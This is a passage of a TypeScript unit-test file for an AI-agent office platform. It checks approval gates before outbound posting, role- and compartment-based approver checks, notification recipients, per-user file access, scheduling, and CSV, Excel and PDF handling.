/**
 * @file `@m2office/core` の単体テスト。承認ゲート・操作の確認・通知の宛先・ファイル処理などを確かめる。
 *
 * データベースを使わず、必要な操作だけを持つ記憶上の永続化層で確かめる。
 * 通しの確認は `npm run smoke` が担う。
 *
 * @see 開発規約 第8章 テスト
 */

import { test } from 'node:test';
import assert from 'node:assert/strict';
import {
  DEFAULT_TENANT_SETTINGS, DEFAULT_USER_SETTINGS, agentDisplayName,
  type AgentDefinition, type Approval, type Artifact, type AuditEvent, type Job, type Notification, type Run,
  type RunStep, type TenantSettings,
} from '@m2office/shared';
import {
  RunEngine, ToolRegistry, BUILTIN_TOOLS, MockWorkspaceConnector, MemoryFileStore, nextRunAt, needsHuman, AUTO_PASS_REASON,
  saveFile, readSheet, renderSheet, parseCsv, extractPdfText,
  ApprovalForbiddenError, ConnectorUnavailableError, hideInternalIds, repeatsArtifact, DefinitionInvalidError, validateDefinition, OFFICIAL_AGENTS, todayJst, describeCall, jpDate,
  type LlmProvider, type LlmRequest, type Repository, type KnowledgeItem,
  applyReviewedRoles, connectionAgent, connectorTools, checkJsonArgs, sanitizeSchema, toWireName, fromWireName,
  type LlmToolRequest, type McpClient, type TenantConnection, type ToolGap, toolGapName, toolGaps,
} from '../src/index.js';

/** 実行エンジンが使う操作だけを持つ、記憶上の永続化層。 */
/** 社内への書き込みにも承認を求める会社の設定（第 0.114.0 版までの既定）。 */
const STRICT_POLICY: TenantSettings['automation'] = { writeInternal: 'require', perAgent: { 'weekly-brief': 'allow' } };

class MemoryRepo {
  jobs: Job[] = [];
  runs: Run[] = [];
  steps: RunStep[] = [];
  approvals: Approval[] = [];
  audits: AuditEvent[] = [];
  notifications: Notification[] = [];
  users = [
    { id: 'u-admin', tenantId: 't', email: 'a@x', displayName: '管理者', roles: ['admin', 'approver'], status: 'active' },
    { id: 'u-member', tenantId: 't', email: 'm@x', displayName: '一般', roles: ['member'], status: 'active' },
  ];
  async getJob(t: string, id: string) { return this.jobs.find((j) => j.tenantId === t && j.id === id) ?? null; }
  async getRun(t: string, id: string) { return this.runs.find((r) => r.tenantId === t && r.id === id) ?? null; }
  async updateRun(run: Run) { this.runs = this.runs.map((r) => (r.id === run.id ? run : r)); }
  async listRunSteps(_t: string, runId: string) { return this.steps.filter((s) => s.runId === runId); }
  async appendRunStep(_t: string, s: RunStep) { this.steps.push(s); }
  async updateRunStep(_t: string, s: RunStep) { this.steps = this.steps.map((x) => (x.id === s.id ? s : x)); }
  async getRunStepById(_t: string, id: string) { return this.steps.find((s) => s.id === id) ?? null; }
  async createApproval(a: Approval) { this.approvals.push(a); }
  async getApproval(t: string, id: string) { return this.approvals.find((a) => a.tenantId === t && a.id === id) ?? null; }
  async updateApproval(a: Approval) { this.approvals = this.approvals.map((x) => (x.id === a.id ? a : x)); }
  async listPendingApprovals(t: string) { return this.approvals.filter((a) => a.tenantId === t && !a.decision); }
  async listRunApprovals(t: string, runId: string) {
    const ids = new Set(this.steps.filter((x) => x.runId === runId).map((x) => x.id));
    return this.approvals.filter((a) => a.tenantId === t && ids.has(a.runStepId));
  }
  // 見本の依頼の入力にはファイルを入れないため、承認は無い
  async listApprovalsForFileInput() { return []; }
  async appendAudit(e: AuditEvent) { this.audits.push(e); }
  async createNotification(n: Notification) { this.notifications.push(n); }
  async findUserById(t: string, id: string) { return this.users.find((u) => u.tenantId === t && u.id === id) ?? null; }
  /** 会社のドメイン（社内かどうかの判定に使う）。見本では依頼者のメールのドメインと同じにする（個人向けのアカウントの会社を試すため）。 */
  async findTenantById(t: string) { const m = this.users.find((u) => u.tenantId === t && u.id === 'u-member'); return { id: t, workspaceDomain: m?.email.split('@')[1] ?? null } as never; }
  async listUsers(t: string) { return this.users.filter((u) => u.tenantId === t); }
  async listNotifications(t: string, userId: string) {
    return this.notifications.filter((n) => n.tenantId === t && n.userId === userId);
  }
  async countNotifications(t: string, userId: string) {
    const mine = this.notifications.filter((n) => n.tenantId === t && n.userId === userId);
    return { total: mine.length, unread: mine.filter((n) => !n.readAt).length };
  }
  artifacts: Artifact[] = [];
  async createArtifact(a: Artifact) { this.artifacts.push(a); }
  async listArtifacts(t: string, runId: string) { return this.artifacts.filter((a) => a.tenantId === t && a.runId === runId); }
  knowledge: KnowledgeItem[] = [];
  async saveKnowledge(k: KnowledgeItem) {
    const prev = this.knowledge.find((x) => x.id === k.id);
    // 由来は最初の登録のときだけ書く（postgres.ts と同じ）
    const next = prev ? { ...k, originRunId: prev.originRunId, googleDerived: prev.googleDerived } : k;
    this.knowledge = [...this.knowledge.filter((x) => x.id !== k.id), next];
  }
  fileRows: Record<string, unknown>[] = [];
  async createFile(f: Record<string, unknown>) { this.fileRows.push(f); }
  async getFile(t: string, id: string) { return this.fileRows.find((f) => f['tenantId'] === t && f['id'] === id) ?? null; }
  // 人の承認の流れを確かめるため、既定は「社内への書き込み: 承認が必要」にしている会社とする。
  // 新しい既定（承認なし。仕様書 第9.4.0節）での自動の通過は、個別のテストで確かめる
  settings: TenantSettings = structuredClone({ ...DEFAULT_TENANT_SETTINGS, automation: STRICT_POLICY });
  async getTenantSettings() { return this.settings; }
  groupsOf: Record<string, string[]> = {};
  compartmentsOf: Record<string, string[]> = {};
  async listUserCompartments(_t: string, u: string) { return this.compartmentsOf[u] ?? []; }
  async listUserGroupIds(_t: string, u: string) { return this.groupsOf[u] ?? []; }
  connections: TenantConnection[] = [];
  async listConnections(t: string) { return this.connections.filter((c) => c.tenantId === t); }
  userSettings = structuredClone(DEFAULT_USER_SETTINGS);
  async getUserSettings() { return this.userSettings; }
}

/** 常に同じツール呼び出しを出力する推論。承認の手前で送信を試みる場合を再現する。 */
class AlwaysCallLlm implements LlmProvider {
  readonly name = 'always-call';
  constructor(private readonly call: { name: string; args: Record<string, unknown> }) {}
  async complete() {
    return { text: '```tool\n' + JSON.stringify(this.call) + '\n```', tokensUsed: 10 };
  }
}

function setup(def: AgentDefinition, call: { name: string; args: Record<string, unknown> }) {
  const repo = new MemoryRepo();
  const connector = new MockWorkspaceConnector();
  const registry = new ToolRegistry();
  for (const t of BUILTIN_TOOLS) registry.register(t);
  const files = new MemoryFileStore();
  const engine = new RunEngine({
    repo: repo as unknown as Repository, llm: new AlwaysCallLlm(call), registry, connector, files,
    resolveDefinition: () => def,
  });
  const now = new Date().toISOString();
  repo.jobs.push({ id: 'j1', tenantId: 't', agentId: def.id, agentVersion: 1, requestedBy: 'u-member',
    origin: 'menu', input: {}, createdAt: now });
  const run: Run = { id: 'r1', jobId: 'j1', tenantId: 't', status: 'running', cursor: 0, startedAt: now,
    endedAt: null, tokensUsed: 0, costJpy: 0, savedMinutes: 0, failureReason: null };
  repo.runs.push(run);
  return { repo, connector, engine, run, files };
}

const SHARE_DEF: AgentDefinition = {
  schemaVersion: 1, id: 'share-test', version: 1, name: 'テスト', category: 'test',
  description: 'テスト', locale: 'ja-JP', compartment: null, inputs: {},
  tools: ['chat.post'],
  steps: [
    { id: 'before', type: 'agent', instruction: '準備する' },
    { id: 'gate', type: 'approval', approverRole: ['approver'], present: '投稿内容' },
    { id: 'share', type: 'agent', instruction: '投稿する' },
  ],
  constraints: [], limits: { maxSteps: 10, maxTokens: 10_000, timeoutSec: 60 },
};

test('承認の手前のステップでは、対外送信のツールを呼べない', async () => {
  const { repo, connector, engine, run } = setup(SHARE_DEF, { name: 'chat.post', args: { text: '漏えい' } });
  const res = await engine.advance(run);
  assert.equal(res.outcome, 'awaiting_approval');
  assert.equal(connector.outbox.length, 0, '承認前に投稿されてはならない');
  assert.ok(repo.audits.some((a) => a.action === 'tool.blocked' && a.targetId === 'chat.post'));
});

test('承認の直後のステップでは、対外送信のツールを呼べる', async () => {
  const { repo, connector, engine, run } = setup(SHARE_DEF, { name: 'chat.post', args: { text: '共有' } });
  const first = await engine.advance(run);
  assert.equal(first.outcome, 'awaiting_approval');
  if (first.outcome !== 'awaiting_approval') return;
  await engine.decideApproval('t', first.approvalId, 'approved', { id: 'u-admin', roles: ['admin', 'approver'] }, null);
  const resumed = (await repo.getRun('t', 'r1'))!;
  const second = await engine.advance({ ...resumed, status: 'running' });
  assert.equal(second.outcome, 'completed');
  assert.equal(connector.outbox.filter((o) => o.kind === 'chat').length, 1);
});

test('依頼者が利用範囲の外なら、実行を進めずに止める（第16.7.4節）', async () => {
  const { repo, connector, engine, run } = setup(SHARE_DEF, { name: 'chat.post', args: { text: '共有します' } });
  repo.settings.access = { scopes: { 'share-test': { groups: ['g-dev'], users: [] } } };
  const res = await engine.advance(run);
  assert.equal(res.outcome, 'failed');
  assert.match(res.outcome === 'failed' ? res.reason : '', /利用範囲の外/);
  assert.equal(connector.outbox.length, 0);
});

test('利用範囲のグループに所属していれば実行できる', async () => {
  const { repo, engine, run } = setup(SHARE_DEF, { name: 'chat.post', args: { text: '共有します' } });
  repo.settings.access = { scopes: { 'share-test': { groups: ['g-dev'], users: [] } } };
  repo.groupsOf['u-member'] = ['g-dev'];
  assert.equal((await engine.advance(run)).outcome, 'awaiting_approval');
});

test('権限区画に属する業務は、区画に入れない依頼者では実行しない（第16.3.6節）', async () => {
  const def = { ...SHARE_DEF, id: 'hr-test', compartment: 'hr' };
  const { repo, engine, run } = setup(def, { name: 'chat.post', args: { text: '共有します' } });
  const res = await engine.advance(run);
  assert.equal(res.outcome, 'failed');
  assert.match(res.outcome === 'failed' ? res.reason : '', /権限区画/);
  repo.runs = repo.runs.map((r) => ({ ...r, status: 'running', endedAt: null, failureReason: null }));
  repo.compartmentsOf['u-member'] = ['hr'];
  assert.equal((await engine.advance((await repo.getRun('t', 'r1'))!)).outcome, 'awaiting_approval', '区画に入れる人なら進む');
});

test('権限区画に属する業務の承認は、区画に入っている承認者だけが判断でき、知らせも区画の人だけ（第9.2.3節）', async () => {
  const def = { ...SHARE_DEF, id: 'hr-approve', compartment: 'hr' };
  const { repo, engine, run } = setup(def, { name: 'chat.post', args: { text: '共有します' } });
  repo.compartmentsOf['u-member'] = ['hr'];
  const first = await engine.advance(run);
  if (first.outcome !== 'awaiting_approval') assert.fail('承認待ちにならない');
  assert.equal(repo.approvals[0]!.compartment, 'hr', '承認に業務の区画を残す');
  // 承認者のロールを持つ管理者でも、区画に入っていなければ知らせも判断もしない
  assert.ok(!repo.notifications.some((n) => n.userId === 'u-admin' && n.kind === 'approval'));
  assert.ok(repo.notifications.some((n) => n.userId === 'u-member' && n.kind === 'failure'), '判断できる人がいなければ依頼した本人に知らせる');
  await assert.rejects(engine.decideApproval('t', first.approvalId, 'approved', { id: 'u-admin', roles: ['admin', 'approver'] }, null), ApprovalForbiddenError);
  // 区画に入れば判断できる（定義の区画で確かめ直す）
  repo.compartmentsOf['u-admin'] = ['hr'];
  await engine.decideApproval('t', first.approvalId, 'approved', { id: 'u-admin', roles: ['admin', 'approver'] }, null);
  assert.equal((await repo.getRun('t', 'r1'))!.status, 'queued');
});

test('区画を持つ前に作った承認でも、判断のときは業務の定義の区画で確かめる（第9.2.3節）', async () => {
  const def = { ...SHARE_DEF, id: 'hr-old', compartment: 'hr' };
  const { repo, engine, run } = setup(def, { name: 'chat.post', args: { text: '共有します' } });
  repo.compartmentsOf['u-member'] = ['hr'];
  const first = await engine.advance(run);
  if (first.outcome !== 'awaiting_approval') assert.fail('承認待ちにならない');
  repo.approvals[0] = { ...repo.approvals[0]!, compartment: null };
  await assert.rejects(engine.decideApproval('t', first.approvalId, 'approved', { id: 'u-admin', roles: ['admin', 'approver'] }, null), ApprovalForbiddenError);
});

test('承認者のロールを持たない利用者は、承認も却下もできない', async () => {
  const { engine, run } = setup(SHARE_DEF, { name: 'chat.post', args: { text: '共有します' } });
  const first = await engine.advance(run);
  if (first.outcome !== 'awaiting_approval') assert.fail('承認待ちにならない');
  for (const decision of ['approved', 'rejected'] as const) {
    await assert.rejects(
      engine.decideApproval('t', first.approvalId, decision, { id: 'u-member', roles: ['member'] }, null),
      ApprovalForbiddenError,
    );
  }
});

test('approver: requester の承認は、依頼した本人だけが判断できる', async () => {
  const def: AgentDefinition = {
    ...SHARE_DEF, id: 'requester-test',
    steps: SHARE_DEF.steps.map((s) =>
      s.type === 'approval' ? { ...s, approver: 'requester' as const, approverRole: [] } : s),
  };
  const { repo, engine, run } = setup(def, { name: 'chat.post', args: { text: '共有します' } });
  const first = await engine.advance(run);
  if (first.outcome !== 'awaiting_approval') assert.fail('承認待ちにならない');
  assert.equal(repo.approvals[0]!.approverUserId, 'u-member', '依頼者が承認者として記録される');

  // 承認者・管理者のロールを持っていても、本人でなければ判断できない
  await assert.rejects(
    engine.decideApproval('t', first.approvalId, 'approved', { id: 'u-admin', roles: ['admin', 'approver'] }, null),
    ApprovalForbiddenError,
  );
  await engine.decideApproval('t', first.approvalId, 'approved', { id: 'u-member', roles: ['member'] }, null);
  assert.equal((await repo.getRun('t', 'r1'))!.status, 'queued', '本人の承認で再開できる');
});

test('adminAlsoWhen: 会社の設定が入なら、本人の承認のあとに同じ段で管理者の承認を加える（本人が管理者なら加えない）', async () => {
  const def: AgentDefinition = {
    ...SHARE_DEF, id: 'admin-also-test',
    steps: SHARE_DEF.steps.map((s) =>
      s.type === 'approval' ? { ...s, approver: 'requester' as const, approverRole: [], adminAlsoWhen: 'cards.bulkMailAdminApproval' as const } : s),
  };
  const { repo, engine, run } = setup(def, { name: 'chat.post', args: { text: '共有します' } });
  repo.users = [
    { id: 'u-member', tenantId: 't', email: 'm@x.example', displayName: '依頼 花子', roles: ['member'], status: 'active' },
    { id: 'u-admin', tenantId: 't', email: 'a@x.example', displayName: '管理 太郎', roles: ['admin'], status: 'active' },
  ] as never;
  repo.settings.cards = { ...repo.settings.cards, bulkMailAdminApproval: true };
  const first = await engine.advance(run);
  if (first.outcome !== 'awaiting_approval') assert.fail('承認待ちにならない');
  await engine.decideApproval('t', first.approvalId, 'approved', { id: 'u-member', roles: ['member'] }, null);
  assert.equal((await repo.getRun('t', 'r1'))!.status, 'awaiting_approval', '本人の承認だけでは進まない');
  const admin = repo.approvals.find((a) => a.decision === null)!;
  assert.deepEqual([admin.approverRole, admin.approverUserId], [['admin'], null]);
  assert.equal(admin.runStepId, repo.approvals[0]!.runStepId, '同じ段の承認');
  assert.equal(admin.present.split('\n')[0], repo.approvals[0]!.present.split('\n')[0], '1 行目は定義の present のまま');
  assert.match(admin.present, /依頼 花子さん（依頼した人）が承認しました/);
  assert.ok(repo.notifications.some((n) => n.userId === 'u-admin'), '管理者に知らせる');
  await assert.rejects(engine.decideApproval('t', admin.id, 'approved', { id: 'u-member', roles: ['member'] }, null), ApprovalForbiddenError);
  await engine.decideApproval('t', admin.id, 'approved', { id: 'u-admin', roles: ['admin'] }, null);
  assert.equal((await repo.getRun('t', 'r1'))!.status, 'queued', '管理者が承認して初めて進む');

  // 依頼した本人が管理者なら、本人の承認で足りる（管理者が 1 人の会社で止まらない）
  const self = setup(def, { name: 'chat.post', args: { text: '共有します' } });
  self.repo.settings.cards = { ...self.repo.settings.cards, bulkMailAdminApproval: true };
  self.repo.jobs = self.repo.jobs.map((j) => ({ ...j, requestedBy: 'u-admin' }));
  const own = await self.engine.advance(self.run);
  if (own.outcome !== 'awaiting_approval') assert.fail('承認待ちにならない');
  await self.engine.decideApproval('t', own.approvalId, 'approved', { id: 'u-admin', roles: ['admin'] }, null);
  assert.equal((await self.repo.getRun('t', 'r1'))!.status, 'queued');
  assert.equal(self.repo.approvals.length, 1);

  // 設定が切りなら加えない
  const off = setup(def, { name: 'chat.post', args: { text: '共有します' } });
  const o = await off.engine.advance(off.run);
  if (o.outcome !== 'awaiting_approval') assert.fail('承認待ちにならない');
  await off.engine.decideApproval('t', o.approvalId, 'approved', { id: 'u-member', roles: ['member'] }, null);
  assert.equal((await off.repo.getRun('t', 'r1'))!.status, 'queued');
});

test('ロールで判断する承認に、ロールの指定が無い定義は拒否する', () => {
  const registry = new ToolRegistry();
  for (const t of BUILTIN_TOOLS) registry.register(t);
  const def: AgentDefinition = {
    ...SHARE_DEF,
    steps: SHARE_DEF.steps.map((s) => (s.type === 'approval' ? { ...s, approverRole: [] } : s)),
  };
  assert.throws(() => validateDefinition(def, registry), DefinitionInvalidError);
});

test('notification.send は依頼者本人にだけ届き、宛先の指定を拒む', async () => {
  const def: AgentDefinition = { ...SHARE_DEF, id: 'notify-test', tools: ['notification.send'],
    steps: [{ id: 'n', type: 'agent', instruction: '通知する' }] };

  // 宛先の扱いだけを確かめるため、操作の確認は省略する設定にする
  const ok = setup(def, { name: 'notification.send', args: { title: '週次', body: '本文' } });
  ok.repo.settings.automation.writeInternal = 'allow';
  await ok.engine.advance(ok.run);
  assert.equal(ok.repo.notifications.length, 1);
  assert.equal(ok.repo.notifications[0]!.userId, 'u-member', '依頼者本人に届く');

  const ng = setup(def, { name: 'notification.send', args: { to: 'u-admin', title: '他人宛' } });
  ng.repo.settings.automation.writeInternal = 'allow';
  await ng.engine.advance(ng.run);
  // 実行が終わったことの通知（第6.5.5.1節）とは別に、ツールの通知が作られていないことを見る
  assert.equal(ng.repo.notifications.filter((n) => n.title === '他人宛').length, 0, '宛先を指定した通知は送らない');
  assert.deepEqual(ng.repo.notifications.map((n) => n.userId), ['u-member'], '他人には届かない');

  const off = setup(def, { name: 'notification.send', args: { kind: 'brief', title: '週次' } });
  off.repo.settings.automation.writeInternal = 'allow';
  off.repo.userSettings.notifications.kinds.brief = false;
  await off.engine.advance(off.run);
  assert.equal(off.repo.notifications.filter((n) => n.kind === 'brief').length, 0, '本人が受け取らないと決めた種類は届けない');
});

const TASK_DEF: AgentDefinition = {
  ...SHARE_DEF, id: 'task-test', tools: ['tasks.create'],
  steps: [
    { id: 'make', type: 'agent', instruction: '起票する' },
    { id: 'after', type: 'agent', instruction: '後片付け' },
  ],
};

test('会社が「承認が必要」にしていれば、社内への書き込みの前に本人の確認を求める', async () => {
  const { repo, connector, engine, run } = setup(TASK_DEF, { name: 'tasks.create', args: { title: '確認後に起票' } });
  const first = await engine.advance(run);
  assert.equal(first.outcome, 'awaiting_approval');
  if (first.outcome !== 'awaiting_approval') return;
  const listed = async () => connector.tasks.list({ tenantId: 't', userId: 'u-member' }, {});
  assert.ok((await listed()).every((t) => t.title !== '確認後に起票'), '確認前は起票しない');
  assert.equal(repo.approvals[0]!.approverUserId, 'u-member', '確認するのは依頼した本人');

  await engine.decideApproval('t', first.approvalId, 'approved', { id: 'u-member', roles: ['member'] }, null);
  const resumed = (await repo.getRun('t', 'r1'))!;
  // 再開後は推論の出力に関係なく、記録した操作を実行する
  await engine.advance({ ...resumed, status: 'running' });
  const created = (await listed()).filter((t) => t.title === '確認後に起票');
  assert.ok(created.length >= 1, '承認した操作が実行される');
});

test('会社の設定で「承認なし」にすると、社内への書き込みをそのまま実行する', async () => {
  const { repo, engine, run } = setup(TASK_DEF, { name: 'tasks.create', args: { title: 'すぐ起票' } });
  repo.settings.automation = { writeInternal: 'allow', perAgent: {} };
  const res = await engine.advance(run);
  assert.equal(res.outcome, 'completed');
  assert.equal(repo.approvals.length, 0);
});

test('AG-05 の例外: エージェントごとの設定が全体の設定より優先される', async () => {
  const def = { ...TASK_DEF, id: 'weekly-brief' };
  const { repo, engine, run } = setup(def, { name: 'tasks.create', args: { title: '例外' } });
  assert.equal(repo.settings.automation.writeInternal, 'require');
  const res = await engine.advance(run);
  assert.equal(res.outcome, 'completed', '業務ごとの「承認なし」が全体の「承認が必要」より優先される');
});

test('無効にされた業務は実行しない', async () => {
  const { repo, engine, run } = setup(TASK_DEF, { name: 'tasks.create', args: {} });
  repo.settings.agents.disabled = ['task-test'];
  const res = await engine.advance(run);
  assert.equal(res.outcome, 'failed');
});

test('ダミー接続は、テナントと利用者ごとに書き込みを分ける', async () => {
  const c = new MockWorkspaceConnector();
  await c.tasks.create({ tenantId: 'a', userId: 'u1' }, { title: 'A 社のタスク', due: null });
  const other = await c.tasks.list({ tenantId: 'b', userId: 'u1' }, {});
  assert.ok(other.every((t) => t.title !== 'A 社のタスク'));
});

test('定時実行の次回時刻は、日本時間の壁時計で求める', () => {
  // 2026-09-22（火）10:00 JST
  const tue = new Date('2026-09-22T01:00:00Z');
  const weekly = nextRunAt({ kind: 'weekly', weekday: 1, hour: 8, minute: 0 }, 'Asia/Tokyo', tue);
  assert.equal(weekly, '2026-09-27T23:00:00.000Z', '次の月曜 8:00 JST');

  const daily = nextRunAt({ kind: 'daily', hour: 8, minute: 30 }, 'Asia/Tokyo', tue);
  assert.equal(daily, '2026-09-22T23:30:00.000Z', '今日の 8:30 は過ぎているので翌日');

  const exact = nextRunAt({ kind: 'daily', hour: 10, minute: 0 }, 'Asia/Tokyo', tue);
  assert.equal(exact, '2026-09-23T01:00:00.000Z', 'ちょうどの時刻は含めず次の回');
});

// ---- 文書を扱う共通ツール（仕様書 第9.4.1節）----

import { readFileSync } from 'node:fs';

const FILE_DEF = (tools: string[]): AgentDefinition => ({
  ...SHARE_DEF, id: 'file-test', tools, steps: [{ id: 'x', type: 'agent', instruction: '読む' }],
});

test('pdf.extract は日本語の PDF から文字を取り出し、部首の文字を通常の漢字に直す', async () => {
  const bytes = new Uint8Array(readFileSync(new URL('./fixtures/invoice-ja.pdf', import.meta.url)));
  const probe = setup(FILE_DEF(['pdf.extract']), { name: 'noop', args: {} });
  const meta = await saveFile(probe.repo as unknown as Repository, probe.files, {
    tenantId: 't', ownerUserId: 'u-member', name: '請求書.pdf', kind: 'pdf', bytes, origin: 'upload', runId: null,
  });
  // 同じ永続化層とファイル置き場を使うため、呼び出しだけを差し替える
  const call = { name: 'pdf.extract', args: { fileId: meta.id } };
  (probe.engine as unknown as { deps: { llm: LlmProvider } }).deps.llm = new AlwaysCallLlm(call);
  await probe.engine.advance(probe.run);
  const out = (probe.repo.steps[0]!.output as { tools: { result: { pages: { text: string }[]; pageCount: number } }[] })
    .tools[0]!.result;
  assert.equal(out.pageCount, 2);
  assert.match(out.pages[0]!.text, /請求金額 110,000 円/);
  assert.match(out.pages[1]!.text, /銀行/);
});

test('他人がアップロードしたファイルは、ID を知っていても読めない', async () => {
  const probe = setup(FILE_DEF(['sheet.read']), { name: 'noop', args: {} });
  const meta = await saveFile(probe.repo as unknown as Repository, probe.files, {
    tenantId: 't', ownerUserId: 'u-admin', name: 'secret.csv', kind: 'csv',
    bytes: new TextEncoder().encode('a,b\n1,2\n'), origin: 'upload', runId: null,
  });
  (probe.engine as unknown as { deps: { llm: LlmProvider } }).deps.llm =
    new AlwaysCallLlm({ name: 'sheet.read', args: { fileId: meta.id } });
  await probe.engine.advance(probe.run); // 依頼者は u-member
  const out = (probe.repo.steps[0]!.output as { tools: { result: { available: boolean } }[] }).tools[0]!.result;
  assert.equal(out.available, false);
});

test('Shift_JIS の CSV を読める', async () => {
  // 「取引先,金額」「株式会社サンプル,110000」を Shift_JIS で表したもの
  const sjis = new Uint8Array([
    0x8e, 0xe6, 0x88, 0xf8, 0x90, 0xe6, 0x2c, 0x8b, 0xe0, 0x8a, 0x7a, 0x0d, 0x0a,
    0x8a, 0x94, 0x8e, 0xae, 0x89, 0xef, 0x8e, 0xd0, 0x83, 0x54, 0x83, 0x93, 0x83, 0x76, 0x83, 0x8b,
    0x2c, 0x31, 0x31, 0x30, 0x30, 0x30, 0x30, 0x0d, 0x0a,
  ]);
  const data = await readSheet(sjis, 'csv');
  assert.equal(data.encoding, 'shift_jis');
  assert.deepEqual(data.rows, [['取引先', '金額'], ['株式会社サンプル', '110000']]);
});

test('CSV の引用符・改行・カンマを正しく分ける', () => {
  assert.deepEqual(parseCsv('a,"b,c","d""e"\r\n"改\n行",x\n'), [['a', 'b,c', 'd"e'], ['改\n行', 'x']]);
});

test('sheet.render の Excel を sheet.read で読み戻すと同じ表になる', async () => {
  const bytes = await renderSheet('入金一覧', ['取引先', '金額'], [['株式会社サンプル', 110000]], 'xlsx');
  const data = await readSheet(bytes, 'xlsx');
  assert.equal(data.sheet, '入金一覧');
  assert.deepEqual(data.rows, [['取引先', '金額'], ['株式会社サンプル', 110000]]);

  const csv = await renderSheet('入金一覧', ['取引先'], [['a,b']], 'csv');
  assert.deepEqual([...csv.slice(0, 3)], [0xef, 0xbb, 0xbf], 'CSV は BOM 付き UTF-8');
});

// ---- 削減時間の推計（仕様書 第6.7.12節）----

test('最後まで完了した実行に、短くなる時間を削減時間として記録する', async () => {
  const def = { ...TASK_DEF, id: 'weekly-brief' }; // 手作業 23 分 → M2Office 3 分、承認なし（Q-53）
  const { repo, engine, run } = setup(def, { name: 'tasks.create', args: { title: 'x' } });
  await engine.advance(run);
  assert.equal((await repo.getRun('t', 'r1'))!.savedMinutes, 20);
});

test('会社が時間を変えていれば、その値を使う', async () => {
  const def = { ...TASK_DEF, id: 'weekly-brief' };
  const { repo, engine, run } = setup(def, { name: 'tasks.create', args: { title: 'x' } });
  repo.settings.effect = { minutesPerRun: {}, works: { 'weekly-brief': { before: 50, after: 5 } } };
  await engine.advance(run);
  assert.equal((await repo.getRun('t', 'r1'))!.savedMinutes, 45);
});

test('途中で終了した実行は、削減時間を 0 とする', async () => {
  const def: AgentDefinition = {
    ...TASK_DEF, id: 'weekly-brief',
    steps: [{ id: 'x', type: 'agent', instruction: '何もしない', onEmpty: 'stop' }, ...TASK_DEF.steps],
  };
  // 空の応答を返す推論で、onEmpty: stop により終了させる
  const probe = setup(def, { name: 'noop', args: {} });
  (probe.engine as unknown as { deps: { llm: LlmProvider } }).deps.llm = {
    name: 'empty', complete: async () => ({ text: '', tokensUsed: 1 }),
  };
  await probe.engine.advance(probe.run);
  const run = (await probe.repo.getRun('t', 'r1'))!;
  assert.equal(run.status, 'completed');
  assert.equal(run.savedMinutes, 0);
});

test('手順の途中で止められた実行は、次の手順を行わず、止めた状態を上書きしない（仕様書 第6.5.2.1節）', async () => {
  const { repo, engine, run } = setup(SHARE_DEF, { name: 'noop', args: {} });
  let cancelledSeen: Run | null = null;
  // 最初の手順の推論の間に、別の処理（連携の解除）が実行を止めたことにする
  (engine as unknown as { deps: { llm: LlmProvider; onCancelled: (r: Run) => Promise<void> } }).deps.llm = {
    name: 'stop-during', async complete() {
      await repo.updateRun({ ...repo.runs[0]!, status: 'cancelled', endedAt: new Date().toISOString(), failureReason: 'Google との連携を解除したため止めました' });
      return { text: '準備しました', tokensUsed: 7 };
    },
  };
  (engine as unknown as { deps: { onCancelled: (r: Run) => Promise<void> } }).deps.onCancelled = async (r) => { cancelledSeen = r; };
  const res = await engine.advance(run);
  assert.deepEqual(res, { outcome: 'cancelled', reason: 'Google との連携を解除したため止めました' });
  assert.equal(repo.runs[0]!.status, 'cancelled', '止めた状態のまま');
  assert.equal(repo.runs[0]!.tokensUsed, 7, '止められる前に使い終えたトークンは記録する');
  assert.equal(repo.approvals.length, 0, '次の手順（承認）へ進まない');
  assert.ok(cancelledSeen, '止められたことを知らせる（後から書き込まれた中身を消すため）');
});

const AG02_MINUTES = OFFICIAL_AGENTS.find((a) => a.id === 'minutes')!;

/**
 * AG-02 の手順ごとに決まったツールを呼ぶ推論。成果物の ID は記憶上の永続化層から拾う。
 *
 * @param extra 手順ごとに足すツール呼び出し（承認②の手前で登録を試みる場合など）
 */
function minutesLlm(repo: MemoryRepo, extra: Record<string, { name: string; args: Record<string, unknown> }[]> = {}): LlmProvider {
  return {
    name: 'minutes-script',
    async complete(req: LlmRequest) {
      const stepId = req.context?.stepId ?? '';
      const artifactId = repo.artifacts[0]?.id ?? 'none';
      const base: Record<string, { name: string; args: Record<string, unknown> }[]> = {
        fetch: [{ name: 'meeting.get_transcript', args: { transcript: '販促は A 案で進めることを決定。' } }],
        draft: [{ name: 'document.create', args: { kind: 'minutes', title: '営業定例の議事録', body: '## 決定事項\n販促は A 案で進める。' } }],
        tasks: [{ name: 'tasks.create', args: { title: 'A 案の準備' } }],
        share: [{ name: 'chat.post', args: { space: 'general', text: '議事録を共有します' } },
          { name: 'knowledge.register', args: { artifactId } }],
      };
      const calls = [...(base[stepId] ?? []), ...(extra[stepId] ?? [])];
      return { text: calls.map((c) => '```tool\n' + JSON.stringify(c) + '\n```').join('\n'), tokensUsed: 10 };
    },
  };
}

/** AG-02 を、承認を 2 回通して最後まで進める。`rejectShare` なら承認②を却下する。 */
async function runMinutes(opts: { rejectShare?: boolean; extra?: Parameters<typeof minutesLlm>[1]; def?: AgentDefinition } = {}) {
  const ctx = setup(opts.def ?? AG02_MINUTES, { name: 'noop', args: {} });
  (ctx.engine as unknown as { deps: { llm: LlmProvider } }).deps.llm = minutesLlm(ctx.repo, opts.extra);
  const admin = { id: 'u-admin', roles: ['admin', 'approver'] };
  const first = await ctx.engine.advance(ctx.run);
  if (first.outcome !== 'awaiting_approval') assert.fail(`承認①で止まらない: ${first.outcome}`);
  await ctx.engine.decideApproval('t', first.approvalId, 'approved', admin, null);
  const second = await ctx.engine.advance({ ...(await ctx.repo.getRun('t', 'r1'))!, status: 'running' });
  if (second.outcome !== 'awaiting_approval') assert.fail(`承認②で止まらない: ${second.outcome}`);
  await ctx.engine.decideApproval('t', second.approvalId, opts.rejectShare ? 'rejected' : 'approved', admin, null);
  if (!opts.rejectShare) {
    assert.equal((await ctx.engine.advance({ ...(await ctx.repo.getRun('t', 'r1'))!, status: 'running' })).outcome, 'completed');
  }
  return ctx;
}

/** ステップの出力から、指定したツールの結果を集める。 */
function resultsOf(repo: MemoryRepo, stepId: string, tool: string): Record<string, unknown>[] {
  return repo.steps.filter((s) => s.stepId === stepId).flatMap((s) =>
    ((s.output as { tools?: { name: string; result?: Record<string, unknown> }[] } | null)?.tools ?? [])
      .filter((t) => t.name === tool).map((t) => t.result ?? {}));
}

test('AG-02 は承認②のあと、承認①で見た議事録をそのまま組織知識に登録する（第9.5.2節）', async () => {
  const { repo } = await runMinutes();
